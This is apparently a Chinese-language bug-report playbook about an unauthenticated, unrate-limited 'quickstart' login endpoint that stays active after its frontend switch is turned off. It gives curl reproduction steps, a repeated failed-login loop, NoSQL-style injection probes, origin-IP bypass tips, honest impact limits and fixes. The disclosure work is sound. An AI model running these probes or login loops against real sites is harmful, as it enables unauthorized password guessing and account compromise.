# /frontend-api/quickstart：前端开关已关、后端仍开放的高危登录等价端点

## 一、结论

站点把「快捷登录」的**前端入口**用服务端配置 `isEnabledQuickStart=false` 关掉了，但后端路由 `POST /frontend-api/quickstart` **没有随之失效**：

1. 它与 `POST /frontend-api/login` 接受**完全相同的凭据字段** `{userToken, password, token}`，命中同一段口令校验逻辑；
2. 该路由**未挂登录鉴权中间件**——零 Cookie 即可抵达业务控制器（空参数回「请将信息填写完整」）；
3. Turnstile 在服务端整体关闭（`isEnableLoginTurnstile=false`），该端点也没有任何等价校验位；
4. 失败请求**无速率限制、无失败锁定、无验证码挑战**——同账号连续 10 次全 200。

⇒ 裸 curl 就能对一条前端不可见、且不带任何自动化防护的登录接口做**无限次在线口令验证**（凭据复用验证 / 凭据强度验证）。

## 二、前置条件

- 零账号 / 零 Cookie / 零 Authorization。
- **必须 `curl --noproxy '*'` 直连**：本机或平台 mitm 代理对该站的 TLS 会断连/改写响应，是本类目标最常见的假阴性来源。
- `POST` + `Content-Type: application/json`。`GET` 同路径返回 404，只有 POST 挂着真实处理器。
- 能读到前端静态资源（`/laike/assets/*.js` 免鉴权）用于契约取证。

## 三、复现步骤

### 步骤 0 — 服务端自证开关（免鉴权配置接口）

```bash
curl -s --noproxy '*' https://<target>/frontend-api/getLoginConfig
```

```json
{"code":1,"data":{"backendVersion":"<构建号>","isEnabledQuickStart":false,
 "isEnableLoginTurnstile":false,"isEnableRegisterTurnstile":false,
 "isEnableMailRegister":true,"isEnableRegister":true,
 "isEnableGitHubLogin":true,"isEnableGoogleLogin":true,"siteName":"<站点名>"}}
```

判据：`isEnabledQuickStart=false` 说明前端已关闭快捷登录；`isEnableLoginTurnstile=false` 说明服务端整体没有 Turnstile。**这两条是后续所有结论的前提，必须先把它们取下来**（否则对方可以辩称"是前端没显示而已"）。

### 步骤 1 — 判活（空参数必须落到业务层）

```bash
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{}' https://<target>/frontend-api/quickstart
# HTTP 200  {"code":0,"msg":"请将信息填写完整"}      (约 43B)
```

同时做三组形态校准，全部应同形（说明不是 WAF/框架兜底）：

```bash
-d ''        # 空 body
-d '{'       # 畸形 JSON
-d '['       # 数组
```

对照：`GET` 同路径 → `HTTP 404`（约 9B），证明**仅 POST 存在**、且不是 SPA fallback。

### 步骤 2 — 主判据：带凭据命中口令校验

```bash
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"userToken":"abc","password":"abc"}' https://<target>/frontend-api/quickstart
# HTTP 200  {"code":0,"msg":"用户不存在或密码错误"}   (约 49B)
```

判据：文案与 `/frontend-api/login` 完全同义 ⇒ 该端点是**登录等价接口**，不是普通提示接口。

### 步骤 3 — 前端契约证明它是登录旁路

前端 bundle 免鉴权可读，直接 grep：

```js
// API 定义层
wl = { login:e=>Q.post("/frontend-api/login",e),
       quickStart:e=>Q.post("/frontend-api/quickstart",e), ... }

// LoginPage 组件
const t={userToken:u.userToken.trim(), password:u.password, token:b.value};
if(p==="quickstart" && d.value){ await U.quickStart(t); window.location.href="/"; return }
await U.login(t);
```

⇒ 与登录**同一份字段、同一个落点（`/`）**，只是换了 URL。这一步是把「疑似」变成「确定」的关键，别省。

### 步骤 4 — 无速率限制 / 无失败锁定

```bash
for i in 1 2 3 4 5; do
  curl -s -o /dev/null -w 'qs:%{http_code} ' --noproxy '*' -X POST \
    -H 'Content-Type: application/json' \
    -d '{"userToken":"nouser_zz_9931","password":"x"}' \
    https://<target>/frontend-api/quickstart
  curl -s -o /dev/null -w 'lg:%{http_code} ' --noproxy '*' -X POST \
    -H 'Content-Type: application/json' \
    -d '{"userToken":"nouser_zz_9931","password":"x"}' \
    https://<target>/frontend-api/login
done; echo
# qs:200 qs:200 qs:200 qs:200 qs:200 lg:200 ... → 10/10 全 200
```

判据：**没有 429、没有 Retry-After、没有验证码挑战、账号不被锁**。抓包时顺手记录响应头和响应体字节数，便于复测比对。

### 步骤 5 — 对照：同站确实有挂了鉴权的端点

```bash
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  https://<target>/frontend-api/getRedemptionList
# {"code":-1,"msg":"用户验证失败，请重新登陆"}
```

这一发用来排除"整个 `/frontend-api/*` 都没鉴权"的误判——缺口是**路由级**的，不是全局的。

### 步骤 6 — 类型混淆/注入阴性（可选，用于封死别的方向）

```bash
-d '{"userToken":123,"password":123}'                    # 同 49B
-d '{"userToken":{"$ne":null},"password":{"$ne":null}}'  # 同 49B
-d '{"userToken":["a"],"password":"b"}'                  # 同 49B
```

⇒ 无 500、无 SQL/驱动报错、无堆栈泄露，别把它写成注入。

## 四、判据汇总表

| 观测点 | 成立 | 不成立 |
|---|---|---|
| `getLoginConfig` | 200 且 `isEnabledQuickStart=false` | 接口需鉴权 / 字段不存在 |
| 空 body POST | 200 业务 JSON（43B 量级） | 401/403（已补鉴权） / 404（路由不存在） |
| 带凭据 POST | 200 "用户不存在或密码错误" | 仍回"请填写完整"（字段名不同，需重取前端契约） |
| 连续失败 | 全部 200，无 429/无锁定 | 出现 429 / 验证码 / 锁定 ⇒ 结论减弱或失效 |
| 同站对照端点 | 401/业务鉴权错误 | 全站皆免鉴权 ⇒ 改按"全站无鉴权"另立条 |

## 五、影响边界（别超卖）

- **已坐实**：一条前端不可见、无验证码、无速率限制、无锁定的登录接口暴露在公网，可无限次在线验证口令。
- **未坐实**：本轮没有任何有效账号被拿下，也没有由此读取任何数据。定向尝试 ≤20 组全部失败 — 写报告时必须如实保留这一句。
- 跨站凭据不互通是常见情况：在关联子域自建账号后拿同组凭据打本端点 → 仍"用户不存在或密码错误"，说明是独立账号体系，**不要**把它写成"跨站通用凭据"。
- 交付等级：仅"防护缺失/可自动化"按 medium 记；命中真实账号并登录后才升级。

## 六、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 全部请求 TLS EOF / 响应乱码 | 走了代理。必须 `--noproxy '*'`，必要时 `--resolve <host>:443:<源站IP>` |
| 空 body POST 回 401/403 | 鉴权中间件已补，本条不成立 |
| 空 body POST 回 404 | 构建已变，路径需从当前 JS chunk 重新推（`grep -oE '"/frontend-api/[^"]+"' *.js`） |
| 回 SPA HTML | 打到了前端域名而非 API 域名，或命中了边缘挑战页 |
| 带凭据仍回"请填写完整" | 字段名随厂商不同（`userToken`/`username`/`account`），必须从前端契约取，别猜 |
| 第 6 次开始 429 | 站点加了限速 ⇒ 结论降级为"有限速的隐蔽登录入口"，仍可写但要改判据 |

## 七、修复要点（给对方的话）

1. **随开关一并失效**：`isEnabledQuickStart=false` 时后端必须返回与之一致的拒绝（403 / 统一业务错误），不能只隐藏前端入口。
2. **补齐鉴权中间件**：把 `/frontend-api/quickstart` 纳入与 `/login` 相同的路由组统一治理。
3. **补齐等价防护**：即便 Turnstile 整体关闭，该端点也应共用登录侧的失败计数与锁定策略。